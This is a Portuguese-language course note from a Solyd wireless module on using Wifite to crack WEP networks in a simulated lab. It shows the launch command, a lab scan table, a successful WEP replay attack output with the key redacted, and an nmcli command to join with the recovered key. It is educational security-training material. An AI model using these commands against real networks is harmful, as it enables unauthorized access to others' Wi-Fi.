---
tags: [curso, wireless, solyd, wifite, wep, wpa]
tipo: curso
fonte: "Solyd"
---

# Wifite

O `Wifite` automatiza a auditoria de redes wireless: faz o scan, escolhe o alvo e executa os ataques de WEP, WPA/WPA2, WPS e WPA3 disponíveis.

## Executando

```bash
sudo wifite --kill
```

O `--kill` encerra processos que atrapalham o modo monitor (NetworkManager, `wpa_supplicant`, `dhclient`). Selecione a interface do laboratório; se estiver testando redes reais, use o adaptador externo (`wlan1`).

Após o scan, o Wifite lista as redes e pede o número do alvo:

```text
 NUM  ESSID                        CH  ENCR           PWR   WPS       CLI
───────────────────────────────────────────────────────────────────────────────
   1  vodafone7123                 9  WPA2 -P        72    -         -
   2  wifi-old                     1  WEP            72    -         1
   3  MOVISTAR_JYG2                3  WPA2 -P        72    -         -
   4  wifi-IT                     11  W2/W3          72    -         -
   5  (F0:9F:C2:6A:88:26)         11  OPN            72    -         -
   6  wifi-management             11  W2/W3+         72    -         -
   7  MiFibra-5-D6G3               6  WPA2 -P        72    -         -
   8  WIFI-JUAN                    6  WPA2 -P        72    -         -
   9  wifi-guest                   6  OPN            72    -         1
  10  wifi-mobile                  6  WPA2 -P        72    -         1
```

As redes acima são simuladas pelo laboratório do curso (ver [[Laboratório]]). Em um ambiente real, o scan mostraria as redes vizinhas.

## Ataque WEP

O WEP usa IVs de 24 bits e é quebrado com a captura de IVs suficientes:

```text
wifi-old (72db) WEP replay: 21179/10000 IVs, fakeauth, Replaying @ 600/sec
[+] replay WEP attack successful

[+]      ESSID: wifi-old
[+]      BSSID: F0:9F:C2:AA:19:29
[+] Encryption: WEP
[+]    Hex Key: <chave-WEP>
[+] Session updated: target F0:9F:C2:AA:19:29 marked as completed
[+] saved result to cracked.json (1 total)
[+] Finished attacking 1 target(s), exiting
[+] Session completed and cleaned up
```

A chave do laboratório foi omitida. O Wifite grava o resultado em `cracked.json`; no seu laboratório, use a chave retornada para se conectar:

```bash
nmcli dev wifi connect wifi-old password <chave-WEP>
```

Para WPA/WPA2, o Wifite captura o handshake e tenta um dicionário; para WPS, testa PINs e Pixie Dust; para WPA3, depende da configuração e do suporte do adaptador.

## Links relacionados

- [[Cursos/Solyd/Wireless/_index|Wireless — índice]]
- [[Manipulando interface Wireless]]
- [[Descobrir redes ocultas]]
- [[Laboratório]]
